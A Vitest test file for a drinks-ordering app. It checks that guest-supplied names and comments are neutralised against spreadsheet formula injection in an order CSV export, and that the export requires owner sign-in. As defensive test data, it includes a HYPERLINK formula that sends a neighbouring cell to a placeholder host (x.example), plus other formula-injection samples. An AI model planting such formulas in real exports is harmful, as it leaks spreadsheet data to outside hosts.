// GET /api/export/orders over a real socket, with storage mocked (no
// database), plus the helper that makes guest text safe for spreadsheets.
import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";
import express from "express";
import type { Server } from "http";
import type { AddressInfo } from "net";
import { neutraliseFormula, parseCSV } from "./csv";

const storage = vi.hoisted(() => ({ getAllOrdersForExport: vi.fn() }));

vi.mock("./storage", () => ({ storage }));
vi.mock("./replit_integrations/object_storage", () => ({
  registerObjectStorageRoutes: () => {},
}));

describe("neutraliseFormula", () => {
  it("leaves ordinary text alone", () => {
    expect(neutraliseFormula("Alex")).toBe("Alex");
    expect(neutraliseFormula("extra ice, no garnish")).toBe("extra ice, no garnish");
    expect(neutraliseFormula("2 + 2 = 4")).toBe("2 + 2 = 4");
    expect(neutraliseFormula("")).toBe("");
    expect(neutraliseFormula(null)).toBe("");
    expect(neutraliseFormula(undefined)).toBe("");
  });

  it("prefixes text a spreadsheet would run as a formula", () => {
    for (const start of ["=", "+", "-", "@", "\t", "\r"]) {
      expect(neutraliseFormula(`${start}SUM(A1:A9)`)).toBe(`'${start}SUM(A1:A9)`);
    }
    expect(neutraliseFormula('=HYPERLINK("http://x.example/?"&A2,"hi")')).toBe(`'=HYPERLINK("http://x.example/?"&A2,"hi")`);
    expect(neutraliseFormula("-1 ice cube")).toBe("'-1 ice cube");
  });
});

describe("GET /api/export/orders", () => {
  let server: Server;
  let base: string;

  beforeAll(async () => {
    const { registerRoutes } = await import("./routes");
    const app = express();
    app.use(express.json());
    app.use((req, _res, next) => {
      (req as any).session = { isAuthenticated: req.headers["x-test-owner"] === "1" };
      next();
    });
    server = await registerRoutes(app);
    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterAll(async () => {
    await new Promise((resolve) => server.close(resolve));
  });

  it("needs the owner to be signed in", async () => {
    expect((await fetch(`${base}/api/export/orders`)).status).toBe(401);
  });

  it("writes guest text as text, and dates as ISO 8601", async () => {
    storage.getAllOrdersForExport.mockResolvedValue([
      {
        id: "o1",
        drinkId: "d1",
        menuId: "m1",
        guestName: '=HYPERLINK("http://x.example/?"&A2,"Click")',
        comments: "@SUM(1+1), then more",
        asMocktail: false,
        status: "requested",
        requestedAt: new Date("2026-12-23T20:15:00.000Z"),
        completedAt: null,
        drinkName: "Negroni",
      },
      {
        id: "o2",
        drinkId: "d1",
        menuId: "m1",
        guestName: "Sam",
        comments: null,
        asMocktail: true,
        status: "served",
        requestedAt: new Date("2026-12-23T20:16:30.000Z"),
        completedAt: new Date("2026-12-23T20:20:00.000Z"),
        clearedAt: new Date("2026-12-23T23:00:00.000Z"),
        drinkName: "Negroni",
      },
    ]);

    const res = await fetch(`${base}/api/export/orders`, { headers: { "x-test-owner": "1" } });
    expect(res.status).toBe(200);
    const { headers, rows, error } = parseCSV(await res.text());
    expect(error).toBeUndefined();
    const cell = (row: string[], name: string) => row[headers.indexOf(name)];

    // No guest-supplied cell starts with a character a spreadsheet runs.
    for (const row of rows) {
      for (const name of ["guestName", "comments"]) expect(cell(row, name)).not.toMatch(/^[=+\-@\t\r]/);
    }
    expect(cell(rows[0], "guestName")).toBe(`'=HYPERLINK("http://x.example/?"&A2,"Click")`);
    expect(cell(rows[0], "comments")).toBe("'@SUM(1+1), then more");
    expect(cell(rows[1], "guestName")).toBe("Sam");
    expect(cell(rows[0], "requestedAt")).toBe("2026-12-23T20:15:00.000Z");
    expect(cell(rows[0], "completedAt")).toBe("");
    // A cleared order is still exported, with the time it was cleared.
    expect(cell(rows[0], "clearedAt")).toBe("");
    expect(cell(rows[1], "status")).toBe("served");
    expect(cell(rows[1], "clearedAt")).toBe("2026-12-23T23:00:00.000Z");
    // Ids and other columns are untouched.
    expect(cell(rows[0], "id")).toBe("o1");
    expect(cell(rows[1], "asMocktail")).toBe("true");
  });
});
